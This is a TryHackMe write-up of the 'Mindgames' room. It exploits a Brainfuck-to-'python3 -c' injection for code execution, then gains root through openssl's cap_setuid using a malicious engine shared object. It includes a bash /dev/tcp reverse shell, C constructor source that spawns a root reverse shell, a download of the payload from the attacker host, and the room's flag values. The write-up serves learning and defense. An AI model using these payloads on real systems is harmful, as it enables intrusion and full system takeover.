---
tags:
  - CTF
  - TryHackMe
  - writeup
  - brainfuck
  - python-exec
  - rce
  - linux-privesc
  - capabilities
  - cap-setuid
  - openssl
  - shared-object
  - go-webapp
difficulty: Medium
platform: TryHackMe
date: 2026-05-13
status: Pwned ✅
flags:
  user: thm{411f7d38247ff441ce4e134b459b6268}
  root: thm{1974a617cc84c5b51411c283544ee254}
---

# Mindgames — TryHackMe

## Summary

Mindgames presents a custom Go web application that advertises itself as a Brainfuck interpreter. The actual backend pipeline is more interesting: the server runs the submitted Brainfuck source, then takes the BF program's standard output and passes it to `python3 -c` for execution. Crafting Brainfuck whose output is valid Python yields arbitrary command execution as the `mindgames` user. Privilege escalation to root uses the `cap_setuid+ep` Linux capability set on `/usr/bin/openssl`: a malicious shared object loaded via `openssl -engine` runs its constructor inside the privileged openssl process, calls `setuid(0)`, and spawns a root shell.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `thm{411f7d38247ff441ce4e134b459b6268}` |
| Root flag | `thm{1974a617cc84c5b51411c283544ee254}` |

---

## Enumeration

```bash
echo "<IP> mindgames.thm" | sudo tee -a /etc/hosts

# Top-1000 with service detection + scripts
sudo nmap -sCV -T4 --open -oN nmap-initial.txt <IP>
# 22/tcp  open  ssh    OpenSSH 7.6p1 Ubuntu (18.04 era)
# 80/tcp  open  http   Golang net/http server

# Full TCP sweep confirms nothing else is exposed
sudo nmap -p- -T4 --min-rate 2000 --open -oN nmap-allports.txt <IP>
```

Two ports. The Go `net/http` fingerprint is nmap's generic match for Go binaries serving HTTP, not an actual Go-IPFS or InfluxDB instance — it means the box owner rolled their own Go web app.

Web recon:

```bash
curl -sv http://mindgames.thm/ -o index.html

gobuster dir -u http://mindgames.thm/ \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 50 -x html,txt,json -b 404
# Only index.html — no hidden directories
```

The landing page advertises a "Brainfuck-as-a-service" toy with two example programs (Hello World and Fibonacci) and a textarea wired to `POST /api/bf` via `main.js`. Content-Type is `text/plain`, body is the raw BF source, and the response body is the program's stdout.

---

## Step 1 — Probe the interpreter

Before assuming this is a vanilla Brainfuck VM, baseline-test it with a few diagnostic payloads.

```bash
URL="http://mindgames.thm/api/bf"

# Sanity: print 'A' (ASCII 65)
curl -s -X POST "$URL" -H "Content-Type: text/plain" \
  --data-binary '++++++++[>++++++++<-]>+.'
# Response: NameError: name 'A' is not defined
#                                                  ^ Python traceback!
```

> [!important]
> **Probe before exploiting.** A single sanity test exposed the whole architecture. Sending a BF program that prints `A` produced a Python `NameError`, which is not something a BF interpreter can emit. The server is running the BF, capturing its stdout, then handing that string to Python for execution.

Additional probes confirmed the pattern:

| Probe | BF Source | Behavior |
|---|---|---|
| Sanity | `++++++++[>++++++++<-]>+.` | Python `NameError: name 'A' is not defined` |
| Decrement-from-0 | `-.` | `UnicodeEncodeError: 'utf-8' codec can't encode character '\udcff'` |
| Unmatched bracket | `[` | HTTP 200, empty body |
| Bare token | `id` | HTTP 200, empty body (BF ignores non-BF chars, stdout empty, Python eval'd empty string) |

The `'\udcff'` surrogate-escape error in the decrement-from-zero case is the smoking gun: that's Python trying to encode an undecodable byte back out as a command-line argument. The full chain is approximately:

```
HTTP POST /api/bf
  → Go server runs BF interpreter
  → BF stdout captured
  → subprocess.run(['python3', '-c', bf_stdout], capture_output=True)
  → HTTP response body = python3 stdout
```

---

## Step 2 — Identify exec vs eval

```bash
cat > ~/ctf/mindgames/bfgen.py <<'EOF'
#!/usr/bin/env python3
import sys

def bf_for(text: str) -> str:
    """Naive BF encoder: walk a single cell up/down to each byte, print each."""
    out, cur = [], 0
    for ch in text:
        target = ord(ch)
        diff = target - cur
        out.append(('+' if diff > 0 else '-') * abs(diff))
        out.append('.')
        cur = target
    return ''.join(out)

if __name__ == "__main__":
    print(bf_for(sys.argv[1]))
EOF
```

Test with a bare expression versus a `print()` call:

```bash
# 'print(1+1)' through the chain should return '2' if exec, '2' if eval (both work)
PAY=$(python3 bfgen.py 'print(1+1)')
curl -s -X POST "$URL" -H "Content-Type: text/plain" --data-binary "$PAY"
# Response: 2

# '1+1' alone: eval returns 2, exec returns nothing (bare expression statement)
PAY=$(python3 bfgen.py '1+1')
curl -s -X POST "$URL" -H "Content-Type: text/plain" --data-binary "$PAY"
# Response: (empty) -> confirms exec, not eval
```

> [!tip]
> **Distinguishing `exec()` from `eval()` matters.** `eval()` only accepts expressions and returns their value. `exec()` accepts statements (including imports and assignments) but discards expression values — output only happens via side effects like `print()`. If your payload returns nothing, wrap it in `print()`.

---

## Step 3 — RCE via `os.popen`

Since this is `exec()`, we have access to full statements. Confirm command execution:

```bash
PAY=$(python3 bfgen.py "print(__import__('os').popen('id').read())")
curl -s -X POST "$URL" -H "Content-Type: text/plain" --data-binary "$PAY"
# uid=1001(mindgames) gid=1001(mindgames) groups=1001(mindgames)
```

`__import__('os').popen(...).read()` is the right primitive here even though `exec()` allows full statements:
- Single expression, fits any context
- Returns command output as a string
- `print()` around it routes the output through the captured stdout the server returns

Recon while we have RCE:

```bash
PAY=$(python3 bfgen.py "print(__import__('os').popen('hostname; uname -a; ls /home').read())")
curl -s -X POST "$URL" -H "Content-Type: text/plain" --data-binary "$PAY"
# mindgames
# Linux mindgames 4.15.0-99-generic ... Ubuntu 18.04 x86_64
# mindgames  tryhackme
```

---

## Step 4 — Reverse shell

```bash
# Listener
rlwrap nc -lnvp 4444

# Trigger
URL="http://mindgames.thm/api/bf"
LHOST="<YOUR_IP>"
LPORT="4444"
PAYLOAD="__import__('os').system('bash -c \"bash -i >& /dev/tcp/${LHOST}/${LPORT} 0>&1\"')"
BF=$(python3 ~/ctf/mindgames/bfgen.py "$PAYLOAD")
curl -s -X POST "$URL" -H "Content-Type: text/plain" --data-binary "$BF" --max-time 5
```

Shell lands. TTY upgrade:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
# Enter
export TERM=xterm
```

> [!warning]
> **Do the TTY upgrade one line at a time.** Pasting all four commands at once queues them into stages of the shell that don't exist yet. Wait for the `pty.spawn` prompt before sending Ctrl-Z, wait for the local Kali prompt before `stty raw -echo; fg`, and press Enter once after `fg` because it produces no visible output.

Grab the user flag:

```bash
cat /home/mindgames/user.txt
# thm{411f7d38247ff441ce4e134b459b6268}
```

---

## Step 5 — Privesc enumeration

Standard sweep:

```bash
getcap -r / 2>/dev/null
# /usr/bin/mtr-packet = cap_net_raw+ep
# /usr/bin/openssl = cap_setuid+ep            <-- privesc target
# /home/mindgames/webserver/server = cap_net_bind_service+ep

sudo -l   # prompts for password (we don't have it) - skip, don't burn attempts

find / -perm -4000 -type f 2>/dev/null
# Standard SUID set only; nothing custom

ps -ef | grep -E 'webserver|mindgames'
# mindgames 849 1 /home/mindgames/webserver/server
# Web app runs as mindgames - not a privesc vector itself
```

> [!note]
> **`cap_setuid+ep` on a binary is `sudo` without the password prompt.** The `e` (effective) and `p` (permitted) flag bits mean the capability is active the moment the binary is executed, by any user. The kernel allows that process to call `setuid(0)` and become root.

---

## Step 6 — Privesc via openssl `cap_setuid` and a malicious engine

openssl loads cryptographic engines as shared objects via `dlopen()` when invoked with `-engine <path>`. A `.so` constructor function runs *during* `dlopen()`, before openssl does anything with the engine — and at that point the constructor is executing inside the openssl process, which holds `cap_setuid`.

Build the payload (on Kali, since gcc on target wasn't confirmed):

```c
// pwn2.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void __attribute__((constructor)) pwn(void) {
    setuid(0);
    setgid(0);
    system("bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4445 0>&1' &");
}
```

```bash
# On Kali
gcc -fPIC -shared -nostartfiles -o pwn2.so pwn2.c
python3 -m http.server 8000
```

```bash
# On target
cd /tmp
curl -s -o pwn2.so http://<YOUR_IP>:8000/pwn2.so

# New listener on Kali first:
#   rlwrap nc -lnvp 4445

openssl req -engine /tmp/pwn2.so 2>/dev/null
```

The reverse shell on 4445 lands as root:

```bash
id
# uid=0(root) gid=1001(mindgames) groups=1001(mindgames)
cat /root/root.txt
# thm{1974a617cc84c5b51411c283544ee254}
```

> [!warning]
> **Don't drop an interactive shell from a constructor.** A first attempt with `system("/bin/bash -p")` inside the constructor hung silently — bash was running but attached to openssl's mangled stdin/stdout. Backgrounding a reverse shell with `&` lets the constructor return, openssl exits on the bogus engine, and the reverse shell connects in a clean process. Same lesson applies to any code-injection primitive that runs inside an unrelated host process.

---

## Attack Chain Summary

```
Port 80: custom Go web app (mindgames.thm)
  └─ /api/bf accepts raw text/plain Brainfuck
     └─ BF stdout piped into python3 -c
        └─ Brainfuck encoder produces Python source as BF output
           └─ exec() runs arbitrary Python
              └─ __import__('os').system(bash reverse shell)
                 └─ shell as mindgames (uid 1001)
                    └─ user.txt

  /usr/bin/openssl has cap_setuid+ep
     └─ openssl -engine /tmp/pwn.so loads our .so via dlopen
        └─ __attribute__((constructor)) runs inside openssl
           └─ setuid(0) succeeds (capability held by process)
              └─ backgrounded bash reverse shell to second listener
                 └─ shell as root (uid 0)
                    └─ root.txt
```

---

## Key Concepts

**Brainfuck as a delivery vehicle for Python.** The "interpreter" framing is misdirection. Brainfuck is Turing-complete but extremely tedious to write by hand; what matters here is that any byte sequence can be produced by a trivial encoder that walks a single tape cell to each target value and prints. The exploit is in the *transport*: the BF output flows into `python3 -c`, so the actual programming language we're targeting is Python. The Brainfuck is just an obfuscation layer between us and the underlying `exec()`.

**`python3 -c` as an injection sink.** The pattern of passing untrusted strings to a subprocess invocation of `python3 -c` is structurally identical to passing untrusted strings to `eval()` or `exec()` in-process: full code execution in the host language. The only added complexity is encoding constraints — the wrapper here used surrogateescape error handling, which choked on certain byte values but didn't otherwise restrict the payload. Any system that pipes the output of one program into the source of another evaluator is a code-injection sink waiting to happen.

**Linux capabilities are SUID with finer granularity, not with fewer footguns.** `setcap cap_setuid+ep /usr/bin/openssl` was probably done with good intentions — a more "precise" alternative to `chmod +s`. The result is identical for our purposes: any user can become root by invoking openssl in a way that triggers `setuid()`. The fact that the binary supports `-engine` for loading arbitrary `.so` files turns it into a GTFOBin equivalent. `getcap -r /` should be in every privesc checklist alongside `find / -perm -4000`.

**Constructor functions run during `dlopen`.** GCC's `__attribute__((constructor))` registers a function to run when the shared object is loaded. Because loading happens inside whatever process is calling `dlopen()`, the constructor inherits that process's effective UID and capabilities. This is the same primitive behind `LD_PRELOAD` exploits and is the foundation of any privesc that loads attacker-controlled shared objects into a privileged process.

**Backgrounded shells avoid TTY hijacking.** When a constructor calls `system("/bin/bash -i")` directly, bash inherits the parent process's stdin/stdout/stderr — which may be a TTY in a confusing state, a pipe, or worse. The shell appears to hang because input isn't being routed to it. Backgrounding with `&` and using a reverse shell over a fresh socket sidesteps the entire problem: the shell gets its own clean file descriptors, the constructor returns immediately, and the host process can exit normally.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Don't pipe user-controlled output into language evaluators (`python3 -c`, `eval`, `exec`, `Function()`) | The entire foothold |
| Sandbox code-execution-as-a-service workloads (gVisor, nsjail, Firecracker, seccomp filters) | Limits blast radius if RCE occurs |
| Drop `cap_setuid` from any binary that supports plugin/engine loading | The openssl privesc |
| AppArmor/SELinux profile on openssl restricting `dlopen` paths | Even with the capability, blocks loading from `/tmp` |
| Monitor `getcap -r /` output as part of CI/host hardening | Catches capability drift before it ships |
| Audit-log subprocess invocations from web app processes | Detects the BF→python pipeline at runtime |

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Assuming this was a real Brainfuck interpreter exploit (cell overflow, tape underflow into process memory) | Server isn't actually executing the BF semantics for security; it's running BF then feeding stdout to Python |
| `sudo -l` | Prompted for password we don't have; further attempts would have locked the account |
| Hash cracking | `/etc/shadow` had `*` for every user — no hashes to attack |
| Constructor with interactive shell (`system("/bin/bash -p")`) | Shell ran but stdin/stdout were wedged inside openssl's process; appeared to hang |

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning, service detection |
| `gobuster` | Directory enumeration |
| `curl` | HTTP probing, payload delivery |
| `bfgen.py` (custom) | Encode arbitrary strings as Brainfuck programs |
| `nc` / `rlwrap` | Reverse shell listener |
| `gcc` | Compile malicious shared object |
| `getcap` | Enumerate file capabilities |
| `openssl` | Privesc vector (loads `.so` via `-engine`) |

---

## Lessons Learned

1. **Probe before pattern-matching.** The room frames itself as Brainfuck, the obvious exploitation path is BF-specific memory bugs, but a single diagnostic request (`++++++++[>++++++++<-]>+.`) returned a Python traceback and rewrote the entire attack plan. Always send a baseline payload and read the response carefully before committing to a strategy.
2. **`exec` vs `eval` changes the payload shape.** Confirm which one you're targeting with a discriminating probe (`1+1` vs `print(1+1)`) before crafting RCE. Saves rework.
3. **`getcap -r /` belongs alongside `find / -perm -4000`.** Modern Ubuntu installations grant capabilities to binaries instead of SUID-rooting them. Both are privesc vectors; only one shows up in the legacy enumeration commands.
4. **Constructors run inside the host process.** Anything that loads attacker-controlled shared objects (`LD_PRELOAD`, `openssl -engine`, `python -c "import ctypes; ctypes.CDLL(...)"`, `nginx` modules, etc.) is a privesc primitive when the host process holds elevated privileges.
5. **TTY hygiene in popped shells: paste one line at a time, and prefer reverse shells over interactive ones in constructors.** Most "stuck" reverse shells aren't dead — they're alive but their I/O is attached to the wrong file descriptors.

---

*TryHackMe — Mindgames | Pwned*
